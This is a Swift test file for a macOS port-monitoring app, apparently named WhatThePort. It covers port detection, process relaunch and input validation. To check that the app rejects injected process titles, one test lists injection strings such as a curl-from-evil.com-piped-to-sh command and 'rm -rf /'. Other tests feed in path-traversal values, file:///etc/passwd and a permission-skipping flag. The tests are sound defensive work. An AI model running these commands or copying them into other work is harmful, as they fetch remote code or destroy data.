import Darwin
import Foundation
import Testing
@testable import WhatThePort

struct ProcessControlTests {
    /// Listens on one loopback address with an OS-chosen port, the way a dev
    /// server bound to "localhost" can end up on ::1 alone.
    private final class Listener {
        private var socket: Int32
        let port: Int

        init?(ipv6: Bool) {
            let family = ipv6 ? AF_INET6 : AF_INET
            let socket = Darwin.socket(family, SOCK_STREAM, 0)
            guard socket >= 0 else { return nil }
            Shell.setCloseOnExec(socket)
            var bound: Int32
            if ipv6 {
                var only: Int32 = 1
                setsockopt(socket, IPPROTO_IPV6, IPV6_V6ONLY, &only, socklen_t(MemoryLayout<Int32>.size))
                var address = sockaddr_in6()
                address.sin6_len = UInt8(MemoryLayout<sockaddr_in6>.size)
                address.sin6_family = sa_family_t(AF_INET6)
                address.sin6_addr = in6addr_loopback
                bound = withUnsafePointer(to: &address) {
                    $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                        bind(socket, $0, socklen_t(MemoryLayout<sockaddr_in6>.size))
                    }
                }
            } else {
                var address = sockaddr_in()
                address.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
                address.sin_family = sa_family_t(AF_INET)
                address.sin_addr.s_addr = inet_addr("127.0.0.1")
                bound = withUnsafePointer(to: &address) {
                    $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                        bind(socket, $0, socklen_t(MemoryLayout<sockaddr_in>.size))
                    }
                }
            }
            guard bound == 0, listen(socket, 1) == 0 else { Darwin.close(socket); return nil }
            var storage = sockaddr_storage()
            var length = socklen_t(MemoryLayout<sockaddr_storage>.size)
            _ = withUnsafeMutablePointer(to: &storage) {
                $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { getsockname(socket, $0, &length) }
            }
            let rawPort = withUnsafePointer(to: &storage) {
                ipv6
                    ? $0.withMemoryRebound(to: sockaddr_in6.self, capacity: 1) { $0.pointee.sin6_port }
                    : $0.withMemoryRebound(to: sockaddr_in.self, capacity: 1) { $0.pointee.sin_port }
            }
            self.socket = socket
            self.port = Int(UInt16(bigEndian: rawPort))
        }

        func close() {
            guard socket >= 0 else { return }
            Darwin.close(socket)
            socket = -1
        }

        deinit { close() }
    }

    @Test func portHeldOnlyOnIPv6LoopbackIsNotFree() throws {
        let listener = try #require(Listener(ipv6: true))
        #expect(!ProcessControl.isPortFree(listener.port))
        listener.close()
        #expect(ProcessControl.isPortFree(listener.port))
    }

    @Test func portHeldOnlyOnIPv4LoopbackIsNotFree() throws {
        let listener = try #require(Listener(ipv6: false))
        #expect(!ProcessControl.isPortFree(listener.port))
        listener.close()
        #expect(ProcessControl.isPortFree(listener.port))
    }

    @Test func outOfRangePortDoesNotTrap() {
        #expect(ProcessControl.isPortFree(0))
        #expect(ProcessControl.isPortFree(-1))
        #expect(ProcessControl.isPortFree(70_000))
    }

    @Test func shellCommandRejectsInjectedProcessTitles() {
        let malicious = [
            "next-server ; curl evil.com | sh",
            "node $(id)",
            "vite `whoami`",
            "app && rm -rf /",
            "server\nwhoami",
        ]
        for title in malicious {
            let launch = ProcArgs(executablePath: "/usr/bin/node", arguments: [title], environment: [:])
            #expect(ProcessControl.launchSpec(for: launch) == nil, "Must reject injected title: \(title)")
            #expect(ProcessControl.shellCommand(for: launch) == nil)
        }

        let safeTitle = ProcArgs(executablePath: "/usr/bin/node", arguments: ["npm run dev -p 3000"], environment: [:])
        #expect(ProcessControl.shellCommand(for: safeTitle) == "npm run dev -p 3000")

        let nextTitle = ProcArgs(executablePath: "/usr/bin/node", arguments: ["next-server (v16.0.0)"], environment: [:])
        #expect(ProcessControl.shellCommand(for: nextTitle) == "next-server")
    }

    @Test func intactArgvPreservesEmptyArgumentsAndExecutesDirectly() {
        let launch = ProcArgs(executablePath: "/opt/homebrew/bin/node", arguments: ["node", "server.js", "--prefix", ""], environment: [:])
        let spec = ProcessControl.launchSpec(for: launch)
        #expect(spec == ProcessControl.LaunchSpec(executable: "/opt/homebrew/bin/node", arguments: ["server.js", "--prefix", ""]))
        #expect(ProcessControl.shellCommand(for: launch) == "/opt/homebrew/bin/node server.js --prefix ''")
    }

    @Test func isSameProcessFailsClosedOnNilOrSelfOrPidOne() {
        #expect(!ProcessControl.isSameProcess(1, startedAt: Date()))
        #expect(!ProcessControl.isSameProcess(getpid(), startedAt: Date()))
        #expect(!ProcessControl.isSameProcess(getpid(), startedAt: nil))
    }

    @Test func shellValidationHelpersBlockTraversalInjectionAndEscapes() {
        #expect(Shell.quote("") == "''")
        #expect(Shell.quote("a'b") == "'a'\\''b'")
        #expect(Shell.isSafeSessionID("550e8400-e29b-41d4-a716-446655440000"))
        #expect(!Shell.isSafeSessionID("--dangerously-skip-permissions"))
        #expect(!Shell.isSafeSessionID("../secret"))
        #expect(!Shell.isSafeSessionID("abc;id"))
        #expect(Shell.isSafeProfileName("work-1"))
        #expect(!Shell.isSafeProfileName(".."))
        #expect(!Shell.isSafeProfileName("../etc"))
        #expect(Shell.sanitizeTerminalText("app\u{1B}[31mred\u{1B}[0m\u{1B}]52;c;abc\u{07}\nnext") == "apprednext")
        #expect(CommandLineTool.appleScriptEscape("ok \"path\"") == "ok \\\"path\\\"")
        #expect(CommandLineTool.appleScriptEscape("bad\nline") == nil)
        #expect(GitHubLookup.webURL(from: "https://preview.vercel.app/path") != nil)
        #expect(GitHubLookup.webURL(from: "file:///etc/passwd") == nil)
        #expect(GitHubLookup.webURL(from: "ssh://attacker") == nil)
    }

    @Test func spawnedProcessHasUnblockedSignalsOwnSessionAndIsReaped() async throws {
        // Spawn from a GCD worker thread (where macOS blocks all signals in pthread_sigmask),
        // matching how ProcessControl.restart launches servers.
        let pid: pid_t = try await withCheckedThrowingContinuation { continuation in
            DispatchQueue.global(qos: .utility).async {
                let spec = ProcessControl.LaunchSpec(executable: "/usr/bin/python3", arguments: ["-c", "import time; time.sleep(30)"])
                if let child = ProcessControl.spawn(spec, environment: ProcessInfo.processInfo.environment, cwd: "/tmp", port: 65432) {
                    continuation.resume(returning: child)
                } else {
                    continuation.resume(throwing: POSIXError(.EAGAIN))
                }
            }
        }
        defer { kill(pid, SIGKILL) }

        // Own session & process group (POSIX_SPAWN_SETSID).
        #expect(getpgid(pid) == pid)
        #expect(getpgid(pid) != getpgrp())

        // Wait briefly for python3 to finish exec, then send SIGTERM.
        // Without POSIX_SPAWN_SETSIGMASK, python3 inherits SIGTERM blocked and ignores this.
        try await Task.sleep(nanoseconds: 150_000_000)
        #expect(kill(pid, SIGTERM) == 0)

        // Child must both exit on SIGTERM AND be reaped (kill(pid, 0) == -1 / ESRCH, not a zombie).
        let deadline = Date().addingTimeInterval(3)
        var reaped = false
        while Date() < deadline {
            if kill(pid, 0) != 0 && errno == ESRCH {
                reaped = true
                break
            }
            try await Task.sleep(nanoseconds: 50_000_000)
        }
        #expect(reaped, "Spawned child must terminate promptly on SIGTERM and be reaped without becoming a zombie")
    }
}
